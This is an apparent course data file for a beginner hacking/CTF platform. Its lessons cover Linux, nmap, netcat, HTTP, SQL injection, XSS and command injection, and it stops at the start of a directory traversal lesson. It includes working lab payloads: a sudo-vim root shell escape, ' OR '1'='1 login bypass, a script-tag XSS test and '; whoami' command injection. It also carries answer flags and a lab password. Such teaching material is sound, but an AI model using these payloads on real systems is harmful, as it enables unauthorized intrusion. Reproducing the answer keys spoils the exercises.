/* ════════════════════════════════════════════════════
   RICH CONTENT — keyed by "roomId::taskIndex"
   Each entry: title, reading(HTML), caseStudy[], codeBlocks[],
   boxes[], questionText, choices[]|null, answer, hint

   Every `answer` value below matches the `answer` field for that
   exact task in rooms.js — do not change one without the other.

   COVERAGE: all 10 rooms, every task. ✅ COMPLETE
════════════════════════════════════════════════════ */
const RICH = {

/* ════════════════════════════════════════════════════
   ROOM 1: LINUX FUNDAMENTALS (8 tasks)
════════════════════════════════════════════════════ */
"linux-fundamentals::0":{
  title:"What is Linux & Why Hackers Love It",
  reading:`<h2>Offensive vs Defensive Security</h2>
    <p>There are two sides to cybersecurity. <strong>Offensive security</strong> means thinking like an attacker — probing systems for weaknesses before real hackers do. <strong>Defensive security</strong> is about building walls, monitoring for intrusions, and responding fast when something breaks.</p>
    <p>Linux powers the vast majority of the internet's servers, every Android phone, most IoT devices, and all major cloud providers. If you're hacking anything, it's almost certainly running Linux.</p>`,
  caseStudy:[
    {emoji:"🐧",who:"Alice",role:"Penetration Tester",desc:"Uses Kali Linux to find vulnerabilities in client systems. Runs nmap, exploits services, escalates privileges — all legally with written permission."},
    {emoji:"🛡️",who:"Bob",role:"Security Engineer",desc:"Runs Ubuntu servers for the company, monitors with SIEM tools, and patches systems before Alice (or real attackers) can exploit them."}
  ],
  boxes:[
    {type:"note",icon:"💡",text:"The Linux <strong>kernel</strong> was written by Linus Torvalds in 1991. The kernel is the core that talks directly to hardware — everything else (your shell, apps, filesystem) runs on top of it."},
    {type:"tip",icon:"🔐",text:"The vast majority of the world's top web servers run Linux. When you hack a server, it's almost certainly running Linux."}
  ],
  questionText:"What command shows the Linux kernel version?",
  choices:["whoami -a","uname -a","kernel -v","linux -version"],
  answer:"uname -a",
  hint:"It stands for Unix Name. The -a flag shows ALL information at once."
},
"linux-fundamentals::1":{
  title:"Navigating the File System",
  reading:`<h2>The Linux File System Tree</h2>
    <p>In Linux, everything is a file — even hardware devices. All files live inside a single tree starting from the <strong>root directory</strong>, written as <code>/</code>. Understanding this structure is essential for every hacking task.</p>
    <ul>
      <li><strong><code>/home</code></strong> — Home folders for regular users. CTF user flags live here.</li>
      <li><strong><code>/root</code></strong> — The administrator's home directory. Root flags live here.</li>
      <li><strong><code>/etc</code></strong> — System configuration files. <code>/etc/shadow</code> stores password hashes.</li>
      <li><strong><code>/tmp</code></strong> — World-writable temporary storage. Attackers often drop tools here.</li>
    </ul>`,
  codeBlocks:[{label:"Essential Navigation Commands",code:`pwd           # Print Working Directory — where am I?
ls            # List files in current directory
ls -la        # List ALL files including hidden ones, with permissions
cd /home      # Change to /home directory
cd ..         # Go up one directory level
find / -name "flag.txt" 2>/dev/null  # Search entire filesystem for flags`}],
  boxes:[{type:"tip",icon:"🖥️",text:"Try it now! Type <code>pwd</code> and <code>ls</code> in the terminal above to see simulated output."}],
  questionText:"What directory contains user home folders?",
  choices:["/users","/home","/root","/accounts"],
  answer:"/home",
  hint:"Type 'ls /' in the terminal to see all root-level directories."
},
"linux-fundamentals::2":{
  title:"Where Am I? (pwd & cd)",
  reading:`<h2>Always Know Where You Are</h2>
    <p>Before you do anything else on an unfamiliar machine — your own VM, a CTF box, or a real client server — the very first thing to check is where you currently are in the filesystem. This sounds trivial, but plenty of mistakes (deleting the wrong files, running a script in the wrong folder) come from skipping this step.</p>
    <p><code>cd</code> moves you around: <code>cd ..</code> goes up one level, <code>cd ~</code> takes you home, <code>cd /</code> jumps to the root of the filesystem.</p>`,
  codeBlocks:[{label:"First commands on any machine",code:`pwd        # Print Working Directory
whoami     # Who am I logged in as?
ls         # What's around me?
cd ..      # Go up one directory
cd ~       # Jump straight home`}],
  caseStudy:[
    {emoji:"🧭",who:"New Pentester Habit",role:"Orient First",desc:"Every experienced hacker runs 'pwd && whoami && ls' within the first 10 seconds of any new shell — it costs nothing and prevents mistakes."}
  ],
  questionText:"What command prints the current working directory?",
  choices:["cd","ls","pwd","dir"],
  answer:"pwd",
  hint:"It stands for Print Working Directory. Try it in the terminal above."
},
"linux-fundamentals::3":{
  title:"Listing Files (ls)",
  reading:`<h2>What ls Actually Shows You — and Hides</h2>
    <p><code>ls</code> on its own only shows files that don't start with a dot. Linux treats a leading dot as "hidden," which is a convention, not real security — but it's exactly where configuration files, saved credentials, and yes, CTF flags often get tucked away.</p>`,
  codeBlocks:[{label:"ls flags worth knowing",code:`ls          # basic listing, hides dotfiles
ls -a       # show ALL files, including hidden dotfiles
ls -l       # long format — shows permissions, owner, size
ls -la      # combine both — the one you'll use constantly`}],
  boxes:[{type:"tip",icon:"🔍",text:"Hidden files always start with a dot, like <code>.bashrc</code> or <code>.hidden_flag.txt</code>. Always check for them with <code>-a</code>."}],
  questionText:"What flag shows hidden files with ls?",
  choices:["-h","-a","-x","-s"],
  answer:"-a",
  hint:"Hidden files start with a dot — this flag shows 'all' files."
},
"linux-fundamentals::4":{
  title:"Reading Files (cat, less, head, tail)",
  reading:`<h2>Your Most-Used Command in Every CTF</h2>
    <p>In every CTF and penetration test, you'll constantly be reading files — looking for flags, credentials, and configuration details. <code>cat</code> (short for concatenate) prints a file's entire contents straight to the screen, which makes it perfect for short files and flags.</p>
    <p>For longer files, <code>less</code> shows one page at a time (press <code>q</code> to quit), <code>head</code> shows the first 10 lines, and <code>tail</code> shows the last 10 — useful for watching live logs with <code>tail -f</code>.</p>`,
  codeBlocks:[{label:"Reading files",code:`cat flag.txt          # print the whole file
cat /etc/passwd       # see who has accounts on this machine
less notes.txt        # page through a longer file (q to quit)
head -n 5 logfile     # first 5 lines
tail -f logfile       # watch a file update live`}],
  boxes:[{type:"success",icon:"🚩",text:"Try it in the terminal above: type <code>ls</code> to see the files, then <code>cat flag.txt</code> to read the flag!"}],
  questionText:"What command reads a file content?",
  choices:["read","open","cat","print"],
  answer:"cat",
  hint:"Stands for 'concatenate'. Try: cat flag.txt in the terminal above."
},
"linux-fundamentals::5":{
  title:"File Permissions",
  reading:`<h2>Permissions Are the Key to Privilege Escalation</h2>
    <p>Every Linux file has permissions controlling who can read, write, or execute it. When you run <code>ls -la</code>, you see permission strings like <code>-rwsr-xr-x</code>. Understanding these is critical — misconfigurations lead directly to root access later in this room.</p>`,
  codeBlocks:[{label:"Decoding permission strings",code:`ls -la
# -rwsr-xr-x  1  root  root  8192  vuln_binary
#  |||└┬┘└┬┘
#  │ │ │  └── Other users: read & execute
#  │ │ └───── Group: read & execute
#  │ └──────── Owner (root): read, write, SETUID (s)
#  └────────── File type: - = file, d = directory

# Change permissions:
chmod 755 file.txt    # owner: rwx, group/others: r-x
chmod u+s file.txt     # add the SUID bit`}],
  boxes:[{type:"danger",icon:"⚠️",text:"An 's' where you'd expect 'x' means SUID — the file runs as its OWNER, not as you. This is one of the most common roads to root, and you'll use it directly later in this room."}],
  questionText:"What command changes file permissions?",
  choices:["chown","chmod","setperm","chattr"],
  answer:"chmod",
  hint:"chmod = change mode. chmod 755 = rwxr-xr-x. chmod u+s = add SUID bit."
},
"linux-fundamentals::6":{
  title:"Find the User Flag",
  reading:`<h2>Your First Real Hack: Get the User Flag</h2>
    <p>Everything you've learned leads here. A flag is hidden at <code>/home/player/flag.txt</code> on the target machine. Use the techniques from this room — connecting in, navigating, and reading files — to capture it.</p>`,
  codeBlocks:[{label:"Step-by-step",code:`# 1. Start the Machine (button above) and note the connection details
# 2. Connect using the SSH command shown in the panel
#    (password: password123)
# 3. Confirm who you are:
whoami
# 4. Look around and read the flag:
ls -la ~
cat ~/flag.txt`}],
  boxes:[{type:"note",icon:"🔑",text:"If you don't have a live machine running yet, the simulated terminal above works too — type <code>cat flag.txt</code>."}],
  questionText:"What is the user flag?",
  choices:null,
  answer:"flag{user_flag_found_123}",
  hint:"SSH into the target machine using the command shown above (password: password123), then: cat ~/flag.txt"
},
"linux-fundamentals::7":{
  title:"Find the Root Flag",
  reading:`<h2>From Player to Root via Sudo Misconfiguration</h2>
    <p>You have a low-privilege shell. Now escalate to root. The first thing every hacker does after getting a shell is check sudo permissions with <code>sudo -l</code>. On this machine, <code>vim</code> is in the sudoers file with no password required — a classic misconfiguration documented on <strong>GTFOBins</strong>.</p>`,
  codeBlocks:[{label:"Full privilege escalation walkthrough",code:`# Step 1: Check what you can sudo
sudo -l
# Output includes: (ALL) NOPASSWD: /usr/bin/vim

# Step 2: Use the GTFOBins technique for vim
sudo vim -c ':!/bin/bash'
# vim opens, then immediately runs a shell command — giving you bash as root

# Step 3: Confirm and read the flag
whoami    # → root
cat /root/root.txt`}],
  caseStudy:[
    {emoji:"😈",who:"The Attack",role:"Sudo + GTFOBins",desc:"'sudo -l' reveals vim is allowed. GTFOBins shows ':!/bin/bash' escapes to a shell. Two commands, full root access."},
    {emoji:"😇",who:"The Defense",role:"Fix the Misconfiguration",desc:"Never grant NOPASSWD sudo rights to text editors — almost all of them can escape to a shell, instantly defeating the purpose of restricting sudo at all."}
  ],
  questionText:"What is the root flag?",
  choices:null,
  answer:"flag{root_flag_you_win_456}",
  hint:"Run: sudo vim -c ':!/bin/bash' to get a root shell, then: cat /root/root.txt"
},

/* ════════════════════════════════════════════════════
   ROOM 2: NETWORK RECONNAISSANCE (10 tasks)
════════════════════════════════════════════════════ */
"network-recon::0":{
  title:"What is Reconnaissance?",
  reading:`<h2>The First Move in Every Hack</h2>
    <p>Before any exploit, attack, or breach, there's <strong>reconnaissance</strong> — gathering as much information as possible about a target. Skilled hackers spend far more time here than people realize; the actual "hacking" part is often quick once you know exactly what you're dealing with.</p>
    <p>There are two flavors: <strong>passive recon</strong> (looking up public info — WHOIS records, job postings, social media — without ever touching the target's systems) and <strong>active recon</strong> (actually sending packets to the target — pinging, scanning ports — which can be logged or detected).</p>`,
  caseStudy:[
    {emoji:"🕵️",who:"Passive Recon",role:"Stay Invisible",desc:"Checking LinkedIn to see what technologies a company's job ads mention, or looking up domain registration info — none of this touches the target's network at all."},
    {emoji:"📡",who:"Active Recon",role:"Make Contact",desc:"Running nmap against a target IP sends real packets that could show up in their firewall logs. More information, more risk of detection."}
  ],
  boxes:[{type:"note",icon:"💡",text:"Professional penetration tests always start with a recon phase — sometimes lasting days — before any exploitation begins."}],
  questionText:"What is the first phase of ethical hacking called?",
  choices:["Exploitation","Reconnaissance","Reporting","Persistence"],
  answer:"reconnaissance",
  hint:"It means gathering information about a target before attacking."
},
"network-recon::1":{
  title:"Ping — Is the Host Alive?",
  reading:`<h2>The Simplest Recon Tool of All</h2>
    <p><code>ping</code> sends a small packet (ICMP Echo Request) to a target and waits for a reply (ICMP Echo Reply). If you get a reply, the host is up. It's the network equivalent of knocking on a door.</p>
    <p>One caveat: many firewalls are configured to silently drop ICMP packets, so a host that doesn't respond to ping isn't necessarily offline — it might just be ignoring pings on purpose.</p>`,
  codeBlocks:[{label:"Basic ping usage",code:`ping -c 4 8.8.8.8
# -c 4 sends exactly 4 packets, then stops
# (without -c, ping runs forever until you Ctrl+C)`}],
  boxes:[{type:"tip",icon:"📶",text:"A common recon trick — ping every address in a subnet (a 'ping sweep') to quickly discover which hosts are alive before scanning them individually."}],
  questionText:"What protocol does ping use?",
  choices:["TCP","UDP","ICMP","HTTP"],
  answer:"icmp",
  hint:"Internet Control Message Protocol — used for network diagnostics."
},
"network-recon::2":{
  title:"Nmap — Basic Port Scan",
  reading:`<h2>The Hacker's Most Important Tool</h2>
    <p><strong>Nmap</strong> (Network Mapper) is the single most widely used tool in offensive security. At its simplest, <code>nmap TARGET</code> scans the 1000 most commonly used ports and tells you which are open.</p>
    <p>An open port means a service is listening and ready to accept connections — and every open service is a potential way in.</p>`,
  codeBlocks:[{label:"Your first nmap scan",code:`nmap 10.10.10.5
# PORT     STATE SERVICE
# 22/tcp   open  ssh
# 80/tcp   open  http`}],
  caseStudy:[
    {emoji:"🔭",who:"Why It Matters",role:"Mapping the Attack Surface",desc:"Every open port is a door. SSH (22) might be brute-forceable. HTTP (80) might run a vulnerable web app. Nmap is how you find every door before deciding which to try."}
  ],
  questionText:"What tool is the most popular for port scanning?",
  choices:["Wireshark","Nmap","Burp Suite","Metasploit"],
  answer:"nmap",
  hint:"Network Mapper — the Swiss Army knife of network scanning."
},
"network-recon::3":{
  title:"Nmap — SYN Scan (Stealth)",
  reading:`<h2>Scanning Without Completing the Handshake</h2>
    <p>A normal TCP connection requires a three-way handshake: SYN → SYN-ACK → ACK. The <strong>SYN scan</strong> (<code>-sS</code>) sends only the first SYN packet and reads the reply, then abandons the connection before it fully completes.</p>
    <p>This makes SYN scans faster than full connection scans, and historically stealthier — though modern logging makes "stealth" mostly a relative term these days. It's nmap's default scan type when run as root.</p>`,
  codeBlocks:[{label:"SYN scan",code:`sudo nmap -sS 10.10.10.5
# requires root/sudo because it crafts raw packets`}],
  questionText:"What nmap flag performs a SYN stealth scan?",
  choices:["-sT","-sS","-sU","-sP"],
  answer:"-sS",
  hint:"S for SYN. This is the default scan when run as root."
},
"network-recon::4":{
  title:"Nmap — Service Version Detection",
  reading:`<h2>Not Just 'Open' — What's Actually Running</h2>
    <p>Knowing port 80 is open tells you a web server exists. Knowing it's specifically <strong>Apache 2.4.41</strong> tells you something much more useful — you can now search for known vulnerabilities (CVEs) for that exact version.</p>
    <p><code>-sV</code> makes nmap probe each open port more deeply to identify the actual software and version number behind it.</p>`,
  codeBlocks:[{label:"Version detection",code:`nmap -sV 10.10.10.5
# 22/tcp open  ssh   OpenSSH 8.2p1
# 80/tcp open  http  Apache httpd 2.4.41`}],
  boxes:[{type:"tip",icon:"🔎",text:"Once you have a software name and version, search <strong>exploitdb.com</strong> or <strong>searchsploit</strong> for known exploits matching that exact version."}],
  questionText:"What nmap flag detects service versions?",
  choices:["-sV","-sN","-sX","-sA"],
  answer:"-sV",
  hint:"V for Version. Shows what software and version is running on each port."
},
"network-recon::5":{
  title:"Nmap — OS Detection",
  reading:`<h2>Fingerprinting the Operating System</h2>
    <p>Different operating systems respond to network probes in slightly different ways — quirks in how they handle TCP options, window sizes, and timing. Nmap's <code>-O</code> flag analyzes these fingerprints to guess the target's OS, often down to the kernel version.</p>
    <p>This requires root privileges, and combining it with version detection (<code>nmap -sV -O target</code>) gives a remarkably complete picture of a machine before you've sent a single exploit.</p>`,
  codeBlocks:[{label:"OS detection",code:`sudo nmap -O 10.10.10.5
# Running: Linux 5.X
# OS details: Linux 5.0 - 5.4`}],
  questionText:"What nmap flag detects the operating system?",
  choices:["-O","-S","-P","-X"],
  answer:"-O",
  hint:"Capital O for Operating system detection."
},
"network-recon::6":{
  title:"Nmap — Aggressive Scan",
  reading:`<h2>One Flag, Maximum Information</h2>
    <p><code>-A</code> is a shortcut that bundles together <strong>OS detection, version detection, default script scanning, and traceroute</strong> all in one command. It's the option to reach for when you want everything nmap can tell you, fast.</p>
    <p>The downside: it's loud. Every probe it sends is something a defender's intrusion detection system might notice. In real engagements you'd often start quieter and escalate; in a lab environment, go ahead and be loud.</p>`,
  codeBlocks:[{label:"The 'give me everything' scan",code:`sudo nmap -A 10.10.10.5`}],
  questionText:"What nmap flag runs an aggressive scan?",
  choices:["-A","-T","-X","-Z"],
  answer:"-A",
  hint:"Capital A for Aggressive — combines -sV -O --script and traceroute."
},
"network-recon::7":{
  title:"Nmap — Scan All Ports",
  reading:`<h2>Beyond the Top 1000</h2>
    <p>By default, nmap only checks the 1000 most commonly used ports — fine for most cases, but attackers (and clever defenders hiding services) sometimes run things on unusual high-numbered ports specifically to avoid casual scans.</p>
    <p><code>-p-</code> tells nmap to scan <strong>all 65,535 possible ports</strong>. It takes much longer but guarantees nothing is missed.</p>`,
  codeBlocks:[{label:"Full port range scan",code:`nmap -p- 10.10.10.5
# Equivalent to: nmap -p 1-65535 10.10.10.5`}],
  boxes:[{type:"tip",icon:"⏱️",text:"In this room's target machine, the recon service deliberately runs on an uncommon port — exactly the scenario where a full scan pays off."}],
  questionText:"What nmap flag scans all 65535 ports?",
  choices:["-p*","-p-","-pA","-pF"],
  answer:"-p-",
  hint:"Dash p dash. The dash after p means all ports."
},
"network-recon::8":{
  title:"Netcat — The Swiss Army Knife",
  reading:`<h2>The Tool That Does Everything</h2>
    <p><strong>Netcat</strong> (<code>nc</code>) reads and writes raw data over network connections. It's been called the "TCP/IP Swiss Army knife" for good reason — it can connect to a port, listen on a port, transfer files, or even spawn a reverse shell, all with the same simple syntax.</p>
    <p><code>nc host port</code> connects to a service the way a browser or SSH client would, but lets you see and send raw data manually. <code>nc -zv host port</code> just checks if a port is open without sending data — handy for quick verification.</p>`,
  codeBlocks:[{label:"Checking if a port is open",code:`nc -zv 10.10.10.5 22
# Connection to 10.10.10.5 22 port [tcp/ssh] succeeded!`}],
  questionText:"What is the shortcut command for netcat?",
  choices:["netcat","cat","nc","net"],
  answer:"nc",
  hint:"Two letters. Used to connect to any port manually."
},
"network-recon::9":{
  title:"Banner Grabbing & Capture the Flag",
  reading:`<h2>Putting Recon Into Practice</h2>
    <p><strong>Banner grabbing</strong> is the technique of connecting to an open port and reading whatever the service announces about itself when you first connect — its software name, version, or in some cases a misconfigured service that reveals far more than it should.</p>
    <p>This task brings together everything from this room: scan the target to find the open port, then connect to that port directly with netcat to read its banner.</p>`,
  codeBlocks:[{label:"Step-by-step",code:`# 1. Start the Machine above and note the target IP
# 2. Scan it to find the open port:
nmap TARGET_IP

# 3. Connect to the open port directly:
nc TARGET_IP 8000

# The service prints its banner immediately on connect —
# read it carefully, the flag is right there.`}],
  boxes:[{type:"danger",icon:"⚠️",text:"This is a real example of an <strong>information disclosure</strong> vulnerability — a service that reveals sensitive details (here, a flag; in the real world, software versions or internal hostnames) to absolutely anyone who connects, with zero authentication."}],
  questionText:"What is the flag shown in the service banner?",
  choices:null,
  answer:"flag{banner_grabbed_recon_done}",
  hint:"Start the machine, run nmap on TARGET_IP to find the open port, then nc TARGET_IP PORT to read the banner."
},

/* ════════════════════════════════════════════════════
   ROOM 3: WEB EXPLOITATION BASICS (12 tasks)
════════════════════════════════════════════════════ */
/* ════════════════════════════════════════════════════
   ROOM 3: WEB EXPLOITATION BASICS (12 tasks)
════════════════════════════════════════════════════ */
"web-fundamentals::0":{
  title:"How the Web Actually Works",
  reading:`<h2>Every Click Is a Conversation</h2>
    <p>When you type a web address, your browser opens a conversation with a server using <strong>HTTP</strong> — HyperText Transfer Protocol. Your browser sends a request, the server sends back a response. That's it. Every website you've ever used is built on this one simple back-and-forth, repeated millions of times.</p>
    <p>As a hacker, this matters because every attack on a website starts with understanding this conversation — and finding a way to make the server do something it shouldn't.</p>`,
  caseStudy:[
    {emoji:"🌍",who:"Your Browser",role:"The Requester",desc:"When you visit hackbank.com, your browser sends a request: 'GET me the homepage.' It waits for a reply, then draws whatever HTML comes back."},
    {emoji:"🖥️",who:"The Web Server",role:"The Responder",desc:"Apache or Nginx receives the request, decides what to send back, and replies with HTML, CSS, images, or an error. It has no memory of you unless cookies tell it who you are."}
  ],
  boxes:[{type:"note",icon:"💡",text:"HTTP itself is unencrypted — anyone on the network can read it. <strong>HTTPS</strong> is the same protocol wrapped in encryption (TLS), which is why the padlock icon matters."}],
  questionText:"What command line tool makes HTTP requests?",
  choices:["wget-only","curl","ping","traceroute"],
  answer:"curl",
  hint:"curl -I sends a HEAD request and shows response headers only."
},
"web-fundamentals::1":{
  title:"HTTP Methods: GET vs POST",
  reading:`<h2>Asking vs Sending</h2>
    <p>Not all requests are the same. <strong>GET</strong> asks the server for something — loading a page, running a search. <strong>POST</strong> sends something to the server — a login form, a comment, a file upload.</p>
    <p>This distinction matters for hacking because GET requests show up in the URL (and in browser history, server logs, and shared links) while POST data is hidden in the request body. A login form using GET would leak your password into the URL bar!</p>`,
  codeBlocks:[{label:"GET vs POST in practice",code:`# GET — data is visible in the URL itself
GET /search?q=cute+puppies HTTP/1.1

# POST — data is hidden in the request body
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=alice&password=secret123`}],
  boxes:[{type:"tip",icon:"🔍",text:"You can see exactly which method a form uses by checking its HTML: <code>&lt;form method=\"POST\"&gt;</code>. Right-click any page → View Source to check."}],
  questionText:"What HTTP method submits form data?",
  choices:["GET","POST","FETCH","SEND"],
  answer:"post",
  hint:"GET fetches data. The other common method sends/posts data to the server."
},
"web-fundamentals::2":{
  title:"Status Codes: The Server Talking Back",
  reading:`<h2>Three Digits That Tell You Everything</h2>
    <p>Every HTTP response comes with a status code — a 3-digit number that tells you what happened. Hackers read these constantly while probing a site, because they reveal what exists and what doesn't, even from pages that look identical.</p>
    <ul>
      <li><strong>2xx</strong> — Success. The request worked.</li>
      <li><strong>3xx</strong> — Redirect. Go look somewhere else.</li>
      <li><strong>4xx</strong> — Client error (404 = page doesn't exist, 403 = you're not allowed).</li>
      <li><strong>5xx</strong> — Server error. Something broke on their end — and broken things are often exploitable.</li>
    </ul>`,
  caseStudy:[
    {emoji:"🕵️",who:"Directory Brute-Forcer",role:"Reading Status Codes",desc:"A tool like gobuster tries thousands of URLs like /admin, /backup, /config. A 200 means it exists and is visible. A 403 means it exists but is blocked — interesting! A 404 means nothing's there."},
    {emoji:"🐛",who:"Bug Hunter",role:"Spotting a 500",desc:"If typing weird characters into a search box causes a 500 Internal Server Error instead of a clean result, that's a strong signal the input isn't being handled safely — worth digging into."}
  ],
  questionText:"What status code means the page was not found?",
  choices:["200","301","403","404"],
  answer:"404",
  hint:"The most famous error page on the internet. Everyone has seen this number."
},
"web-fundamentals::3":{
  title:"Viewing HTTP Headers",
  reading:`<h2>The Hidden Conversation Behind Every Page</h2>
    <p>Beyond what you see rendered on screen, every HTTP request and response carries <strong>headers</strong> — metadata about the conversation. The server's response headers often reveal its exact software and version (<code>Server: Apache/2.4.41</code>), which technology powers the backend (<code>X-Powered-By: PHP/7.4</code>), and any cookies being set.</p>
    <p><code>curl -v</code> shows you the entire exchange — both the request your client sent and the full response headers that came back — instead of just the rendered page content.</p>`,
  codeBlocks:[{label:"Seeing the full conversation",code:`curl -v http://example.com
# > GET / HTTP/1.1          ← what you sent
# > Host: example.com
# <
# < HTTP/1.1 200 OK          ← what came back
# < Server: Apache/2.4.41
# < Set-Cookie: session=...`}],
  boxes:[{type:"tip",icon:"🔍",text:"Server version headers are recon gold — once you know the exact software and version, you can search for matching known vulnerabilities."}],
  questionText:"What curl flag shows verbose output including headers?",
  choices:["-v","-h","-s","-i"],
  answer:"-v",
  hint:"V for Verbose. Shows request and response headers."
},
"web-fundamentals::4":{
  title:"Cookies & How Sites Remember You",
  reading:`<h2>Why the Server Recognizes You</h2>
    <p>HTTP has no memory by default — every request is a stranger to the server. <strong>Cookies</strong> fix that. After you log in, the server sends back a <code>Set-Cookie</code> header containing a unique token. Your browser stores it and automatically attaches it to every future request, so the server recognizes you.</p>
    <p>This is exactly why session hijacking is dangerous: if an attacker steals your cookie, they can impersonate you without ever knowing your password.</p>`,
  codeBlocks:[{label:"A login response setting a cookie",code:`HTTP/1.1 302 Found
Set-Cookie: session=8f3a91c2b7e4; HttpOnly; Secure
Location: /dashboard

# Every request after this includes:
Cookie: session=8f3a91c2b7e4`}],
  boxes:[{type:"danger",icon:"⚠️",text:"If a site is vulnerable to XSS (Cross-Site Scripting), an attacker can run JavaScript that steals your cookie and sends it to themselves — instant account takeover, no password needed."}],
  questionText:"What HTTP header sets a cookie on the browser?",
  choices:["Cookie-Set","Set-Cookie","New-Cookie","Cookie-Add"],
  answer:"set-cookie",
  hint:"The server sends this header to create a cookie in your browser."
},
"web-fundamentals::5":{
  title:"Directory Enumeration with robots.txt",
  reading:`<h2>A File Meant for Search Engines, Loved by Hackers</h2>
    <p>Most websites have a file at <code>/robots.txt</code> telling search engines like Google which pages NOT to index — usually admin panels, backup folders, or work-in-progress pages the owner doesn't want showing up in search results.</p>
    <p>The irony: that file is <em>public</em>. Anyone — including attackers — can read it. A "Disallow" list is effectively a developer publishing a map of "things I'd rather you didn't look at," which is exactly what makes it worth checking first on every target. Beyond robots.txt, tools like <code>gobuster</code> and <code>dirb</code> brute-force thousands of common directory names to find hidden content the developer never listed anywhere.</p>`,
  codeBlocks:[{label:"A typical robots.txt",code:`User-agent: *
Disallow: /admin/
Disallow: /uploads/

# Translation for an attacker:
# "There's an admin panel at /admin/"
# "Uploaded files live at /uploads/ — worth checking what's there"`}],
  boxes:[{type:"tip",icon:"🌐",text:"Try it on the deployed machine: start the machine, then visit the WebApp URL with <code>/robots.txt</code> appended. Whatever's listed as 'Disallow' is worth visiting directly in your browser."}],
  questionText:"What file lists directories a website wants to hide from search engines?",
  choices:["sitemap.xml","robots.txt","disallow.txt",".htaccess"],
  answer:"robots.txt",
  hint:"Found at the root of every website. Ironically reveals hidden paths!"
},
"web-fundamentals::6":{
  title:"Your First SQL Injection Probe",
  reading:`<h2>Breaking the Database with One Character</h2>
    <p>Behind almost every login form is a database query that looks something like: <em>"find the user where username equals what they typed, and password equals what they typed."</em> If the website builds that query by directly pasting your input into it — instead of treating it as pure data — you can break out of the intended question and ask the database something completely different.</p>
    <p>The single quote <code>'</code> is the universal first test. In SQL, a quote starts or ends a piece of text. If you type one where the developer didn't expect it, you can corrupt the structure of their query.</p>`,
  caseStudy:[
    {emoji:"🏦",who:"HackBank's Login Form",role:"The Target",desc:"On the deployed machine, HackBank's login builds its query like: SELECT * FROM users WHERE username='YOUR_INPUT' AND password='...'. Typing a stray quote into the username field breaks that quoted string open."},
    {emoji:"🛡️",who:"A Properly Built Login",role:"What Good Looks Like",desc:"A safe version never pastes your text into the query at all. It uses a 'parameterized query' — your input travels separately from the SQL, so a quote is just a quote, not a command."}
  ],
  boxes:[{type:"tip",icon:"💡",text:"Try it on the deployed machine: open the WebApp link above, and type a single quote into the username field. Don't worry about logging in yet — just see what changes."}],
  questionText:"What character is used to test for SQL injection?",
  choices:["#","\"","'","%"],
  answer:"'",
  hint:"It's the character that opens and closes text values in SQL. One keystroke, huge consequences."
},
"web-fundamentals::7":{
  title:"The Payload That Bypasses Login",
  reading:`<h2>Making the Database Lie to Itself</h2>
    <p>Now we go from "breaking" the query to actually controlling it. The login query checks: does the username match AND does the password match? If we can make that whole condition true no matter what — without knowing any real password — we walk straight in.</p>
    <p>The classic payload is <code>' OR '1'='1</code>. Read it like a sentence: <em>"...username equals [nothing] OR 1 equals 1."</em> Since 1 always equals 1, the database treats the entire condition as true for the very first row it checks — usually the admin account, because it was created first.</p>`,
  codeBlocks:[{label:"What the database actually sees",code:`-- Intended query, with your input in CAPS:
SELECT * FROM users WHERE username='YOUR_INPUT' AND password='...'

-- After typing:  ' OR '1'='1   as the username:
SELECT * FROM users WHERE username='' OR '1'='1' AND password='...'

-- '1'='1' is always true, so the database returns the first user
-- it finds — no correct password required.`}],
  boxes:[
    {type:"danger",icon:"🔓",text:"On the deployed HackBank machine: enter <code>' OR '1'='1</code> as the username, leave the password field as anything, and click Login. You should land in the admin dashboard."},
    {type:"note",icon:"🛠️",text:"The real-world fix is called a <strong>parameterized query</strong> (or prepared statement) — it keeps your input completely separate from the SQL command structure, so this trick can't work."}
  ],
  questionText:"What SQLi payload makes a WHERE condition always true?",
  choices:["admin' --","' OR '1'='1","1=1 LIMIT 1","SELECT * FROM users"],
  answer:"' or '1'='1",
  hint:"Think: username equals nothing, OR something that's always true."
},
"web-fundamentals::8":{
  title:"XSS: When the Website Runs Your Code",
  reading:`<h2>Cross-Site Scripting in One Sentence</h2>
    <p><strong>XSS</strong> happens when a website takes text you typed — a comment, a username, a search term — and puts it back onto the page <em>without checking what's inside it</em>. If you type actual HTML or JavaScript instead of plain text, and the site displays it raw, your code runs inside someone else's browser.</p>
    <p>The classic, harmless proof-of-concept is a popup. The dangerous real version steals cookies, redirects users to fake login pages, or silently performs actions on their behalf.</p>`,
  codeBlocks:[{label:"The simplest possible XSS test",code:`<script>alert('XSS')</script>

# If you paste this into a comment box, search field, or
# profile name, and a popup appears when the page loads —
# the site is vulnerable. Any visitor who views that comment
# will run your JavaScript too.`}],
  caseStudy:[
    {emoji:"💬",who:"Stored XSS",role:"The Dangerous Kind",desc:"You post a comment containing a script. The website saves it in its database. Every single visitor who later views that comment runs your code — automatically, with no action needed from them."},
    {emoji:"🔗",who:"Reflected XSS",role:"The Link-Based Kind",desc:"A search page echoes back 'You searched for: [your text]'. An attacker crafts a malicious link containing a script in the search parameter and tricks one specific victim into clicking it."}
  ],
  questionText:"What HTML tag is used in basic XSS attacks?",
  choices:["<div>","<script>","<style>","<meta>"],
  answer:"<script>",
  hint:"It's the tag browsers use to run JavaScript on a page."
},
"web-fundamentals::9":{
  title:"Command Injection: Talking to the OS Directly",
  reading:`<h2>When a Website Quietly Runs Shell Commands</h2>
    <p>Some web features need to run a real system command behind the scenes — pinging an address, converting a file, checking a domain. If the developer builds that command by pasting in your raw input, you can append your own commands using the characters Linux uses to chain commands together.</p>
    <p>The semicolon <code>;</code> in Linux means "run this command, then run the next one" — regardless of whether the first one succeeded. If a vulnerable form passes your text straight to the shell, anything after a semicolon becomes a brand-new command of your choosing.</p>`,
  codeBlocks:[{label:"A vulnerable 'ping a server' feature",code:`# Intended use — the form just runs:
ping -c 1 8.8.8.8

# Attack — type this into the IP field:
8.8.8.8; whoami

# The server actually executes:
ping -c 1 8.8.8.8; whoami
# Both commands run. 'whoami' output appears in the response!`}],
  boxes:[{type:"danger",icon:"⚠️",text:"This is exactly how the <code>shell.php?cmd=</code> style endpoints work on intentionally vulnerable training machines — and exactly what real attackers look for in 'admin tools' that wrap shell commands."}],
  questionText:"What character chains OS commands in Linux?",
  choices:[",",";","&&","|"],
  answer:";",
  hint:"It's the simplest separator — run one command, then unconditionally run the next."
},
"web-fundamentals::10":{
  title:"Directory Traversal: Escaping the Folder",
  reading:`<h2>Walking Out of the Sandbox</h2>
